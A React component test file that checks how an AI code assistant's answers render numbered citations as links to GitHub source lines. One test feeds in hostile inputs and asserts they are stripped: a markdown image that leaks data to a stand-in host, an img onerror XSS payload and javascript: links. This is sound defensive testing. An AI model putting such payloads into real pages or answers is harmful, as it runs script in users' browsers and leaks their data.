import { cleanup, render, screen, within } from "@testing-library/react";
import { afterEach, expect, test } from "vitest";
import type { Citation, Message } from "@/lib/api";
import { AssistantAnswer } from "./messages";

afterEach(cleanup);

function citation(number: number, changes: Partial<Citation> = {}): Citation {
  return {
    number,
    path: "app/services/login.py",
    symbol: "check_password",
    start_line: 10,
    end_line: 24,
    commit_sha: "abc",
    url: `https://github.com/octocat/hello/blob/abc/app/services/login.py#L${number}`,
    ...changes,
  };
}

function show(content: string, citations: Citation[]) {
  const message: Message = {
    id: 1,
    conversation_id: 1,
    role: "assistant",
    content,
    citations,
    created_at: "2026-01-01T00:00:00Z",
  };
  return render(<AssistantAnswer message={message} />).container;
}

test("sources show their path, symbol and lines, and open GitHub", () => {
  show("It checks. [1]", [citation(1), citation(2, { symbol: null, end_line: 10 })]);
  const [first, second] = within(screen.getByRole("region", { name: "Sources" })).getAllByRole(
    "link",
  );

  expect(first.textContent).toContain("app/services/login.py");
  expect(first.textContent).toContain("check_password");
  expect(first.textContent).toContain("Lines 10–24");
  expect(first.getAttribute("href")).toBe(citation(1).url);
  expect(first.getAttribute("rel")).toContain("noopener");
  expect(second.textContent).toContain("Line 10");
});

test("marks after each paragraph become links to their source", () => {
  const container = show("First `x` [1][2]\n\n```python\nx = 1\n```\n\n[2]\n\n- item [1]", [
    citation(1),
    citation(2),
  ]);
  expect(container.querySelector("p")?.textContent).toBe("First x 12");
  const marks = [...container.querySelectorAll(".prose-answer a")];
  expect(marks.map((mark) => mark.textContent)).toEqual(["1", "2", "2", "1"]);
  expect(marks[1].getAttribute("href")).toBe(citation(2).url);
});

test("brackets that are not marks stay as they are", () => {
  const container = show("Use `items[1]` or items[1] first. Unknown [9]", [citation(1)]);
  expect(container.querySelector(".prose-answer")?.textContent?.trim()).toBe(
    "Use items[1] or items[1] first. Unknown 9",
  );
  expect(container.querySelectorAll(".prose-answer a")).toHaveLength(0);
});

test("an answer cannot load images, run HTML or link to other sites", () => {
  const container = show(
    "![x](https://evil.example/?leak) <img src=x onerror=alert(1)> " +
      "[click](https://evil.example) [js](javascript:alert(1)) " +
      "[ok](https://github.com/octocat) [1]",
    [citation(1, { url: "javascript:alert(1)" })],
  );
  expect(container.querySelectorAll("img, script")).toHaveLength(0);
  const targets = [...container.querySelectorAll("a[href]")].map((a) => a.getAttribute("href"));
  expect(targets).toEqual(["https://github.com/octocat"]);
});

test("a question without evidence is not shown as an answer", () => {
  show("I couldn't find enough evidence.", []);
  expect(screen.getByText("I couldn't find enough evidence.")).toBeTruthy();
  expect(screen.queryByRole("region", { name: "Sources" })).toBeNull();
});
